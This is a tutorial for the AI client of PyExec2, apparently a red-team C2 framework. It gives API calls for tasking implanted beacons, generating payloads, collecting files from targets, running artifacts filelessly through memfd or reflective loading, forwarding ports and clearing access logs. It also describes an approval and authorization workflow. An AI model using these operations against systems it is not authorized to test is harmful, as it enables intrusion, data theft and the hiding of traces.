# PyExec2 AI Client Tutorial

`client_ai.py` is a one-shot HTTP JSON client. It uses the same control-plane action API as the Web client, but the token role determines what it may do.

## Roles and approval

- **Human/Web token**: full operator access; bypasses approval policy.
- **AI worker token**: performs C2 actions; in `per_action` mode write actions return `approval_required`.
- **AI approval token**: approves or rejects AI worker actions; cannot approve its own operations.

Server access tokens rotate on every server startup and overwrite `data/server_token.txt`, `data/ai_token.txt`, and `data/ai_approval_token.txt`. Old tokens stop working immediately. The local Web client also generates a fresh Web path token on every startup. `clients/ai/config.json` and `clients/ai/approval_config.json` can use `token_file` to read the current rotating token on every invocation; static `token` values must be updated after a server restart unless `token_file` is configured.

The AI worker cannot call approval decisions. In `per_action` mode, an AI worker action waits for an AI approver or human. Approval does not grant the worker permission to approve itself.

## Configure

Create `config.json` next to `client_ai.py`:

```json
{
  "server": "http://SERVER:61324",
  "token": "",
  "token_file": "../../data/ai_token.txt"
}
```

`token_file` is optional and is read on every client run. Point it at the server's rotating `data/ai_token.txt` (or `data/ai_approval_token.txt` for the approver) so each client run uses the current startup token. An explicit `--token` or `PYEXEC2_TOKEN` still takes precedence.

Startup prints the token files:

- Human/Web token: `data/server_token.txt`
- AI worker token: `data/ai_token.txt`
- AI approval token: `data/ai_approval_token.txt`

Typical setup:

```text
AI worker   -> clients/ai/config.json
AI approver -> clients/ai/approval_config.json
```

## Call

```bash
python3 client_ai.py --action server.status
python3 client_ai.py --action beacon.list
python3 client_ai.py --action task.create --args '{"beacon_id":"beacon_xxx","plugin":"pwd","args":{}}'
python3 client_ai.py --action task.show --args '{"task_id":"task_xxx"}'
python3 client_ai.py --wait-task task_xxx --timeout 60
python3 client_ai.py --action plugin.list --args '{"kind":"implant"}'
python3 client_ai.py --request request.json
```

All output is JSON on stdout.

Discover available actions and roles:

```bash
python3 client_ai.py --list-actions
python3 client_ai.py --action server.capabilities
```

## Plugin IDs and display names

`plugin.list` returns:

- `name`: English plugin/API ID, for example `linux/lcat`, `lmemexec`, `onboard_cpu`. Use this value in `task.create` and onboarding rules.
- `display_name`: Chinese UI label, for example `Linux 读取文件`. Do not pass `display_name` to the API.

Implant base commands such as `pwd`, `ls`, `cat`, `portfwd`, and `memexec` are resolved by the server to the matching Linux (`l*`) or Windows (`w*`) implementation.

## Approval workflow

```bash
# AI worker creates a write action
python3 client_ai.py --action task.create --args '{"beacon_id":"beacon_xxx","plugin":"pwd","args":{}}'

# AI approver checks and decides with its own token
python3 client_ai.py --config approval_config.json --pending
python3 client_ai.py --config approval_config.json --show-approval appr_xxx
python3 client_ai.py --config approval_config.json --approve appr_xxx
python3 client_ai.py --config approval_config.json --reject appr_xxx \
  --advice 'Use a narrower target scope'
```

Wait for an existing task:

```bash
python3 client_ai.py --wait-task task_xxx
```

## Payload and Beacon settings

Payload generation accepts runtime settings:

```bash
python3 client_ai.py --action payload.generate_onetime --args '{
  "listener_id":"lst_xxx",
  "name":"ai-onetime-payload",
  "fast_interval":5,
  "slow_interval":30,
  "finish_delay":5,
  "jitter":0.2,
  "max_concurrent_tasks":8
}'
```

`payload.generate_onetime` creates a fixed beacon_id/token one-time payload. Its bootstrap makes one claim request, receives the formal stage2 payload when the fixed identity is not alive, and terminates itself when the same beacon_id/token is already online.

Registration payload `max_instances` must be `1..4294967295`; there is no unlimited registration mode.

Update a live Beacon:

```bash
python3 client_ai.py --action beacon.settings --args '{
  "beacon_id":"beacon_xxx",
  "settings":{
    "fast_interval":4,
    "slow_interval":120,
    "finish_delay":3,
    "jitter":0.15,
    "max_concurrent_tasks":6,
    "current_interval":5
  }
}'
```

Protocol upgrade:

```bash
python3 client_ai.py --action protocol.upgrade --args '{
  "beacon_id":"beacon_xxx",
  "protocol":"tcp",
  "host":"127.0.0.1",
  "port":19022
}'
```

## Data plane and file management

Check the managed 61325 listener first:

```bash
python3 client_ai.py --action data_plane.get
```

Collect a target file to the server:

```bash
python3 client_ai.py --action file.collect --args '{"beacon_id":"beacon_xxx","path":"/tmp/report.txt"}'
```

Push a server artifact to a target path:

```bash
python3 client_ai.py --action file.artifact.list
python3 client_ai.py --action file.push --args '{"beacon_id":"beacon_xxx","artifact_id":"file_xxx","path":"/tmp/tool.bin"}'
```

Read data-plane access logs:

```bash
python3 client_ai.py --action data_plane.access_logs --args '{"limit":200}'
```

AI readers receive redacted log entries. Clearing logs is irreversible; only do it when explicitly requested:

```bash
python3 client_ai.py --action data_plane.access_logs.clear
```

## In-memory execution

Server artifact execution does not write the executable to the target disk:

```bash
python3 client_ai.py --action data_plane.get
python3 client_ai.py --action file.artifact.list
python3 client_ai.py --action file.memexec --args '{
  "beacon_id":"beacon_xxx",
  "artifact_id":"file_xxx",
  "compress":true,
  "timeout":60
}'
python3 client_ai.py --wait-task task_xxx --timeout 60
```

Behavior:

- Linux: ELF is decompressed in memory and executed from `os.memfd_create()` / `/proc/self/fd/<fd>` via `lmemexec`.
- Windows: PE is loaded reflectively inside the current Beacon process via `wmemexec`.
- The server creates an ephemeral compressed delivery artifact and one-time ticket; they are cleaned up automatically.
- Result data includes `memory_only`, `loader`, `exit_code`, and `sha256`.

Direct target command form:

```bash
python3 client_ai.py --action task.create --args '{
  "beacon_id":"beacon_xxx",
  "plugin":"memexec",
  "args":{"path":"/tmp/program","timeout":60}
}'
```

## Port forwarding

```bash
# Start a target-side TCP forward; target supports IP:port, domain:port, or URL:port
python3 client_ai.py --action task.create --args '{
  "beacon_id":"beacon_xxx",
  "plugin":"portfwd",
  "args":{"port":8888,"target":"10.0.0.5:80"}
}'

# List or stop forwards on the target
python3 client_ai.py --action task.create --args '{
  "beacon_id":"beacon_xxx",
  "plugin":"portfwd",
  "args":{"op":"list"}
}'
```

## Onboarding rules

Discover onboarding plugins:

```bash
python3 client_ai.py --action plugin.list --args '{"kind":"server"}'
```

Use the plugin's English `name` in the rule:

```bash
python3 client_ai.py --action onboard.rules.add --args '{
  "name":"CPU minimum",
  "plugin":"onboard_cpu",
  "allow_pattern":"",
  "deny_pattern":"",
  "threshold_operator":">=",
  "threshold_value":2,
  "enabled":true
}'
```

## Local Web features

The local Web client (default port 61323) provides notebooks, flowchart/topology drawing, access-log UI, browser file upload, plugin UI, approvals, and built-in AI Agent configuration. These browser features are local UI features, not control-plane C2 actions. Red-team notebooks marked as AI Skill are injected into the built-in AI Agent system prompt as playbooks.

## Safety

- Do not place tokens, large file bytes, or large Base64 blobs in model context.
- Use read-only actions first when uncertain.
- Poll `task.show` until a terminal state; never report `queued` as executed.
- `data_plane.access_logs.clear`, `file.artifact.delete`, and `beacon.clear_all` are irreversible; require explicit user authorization.
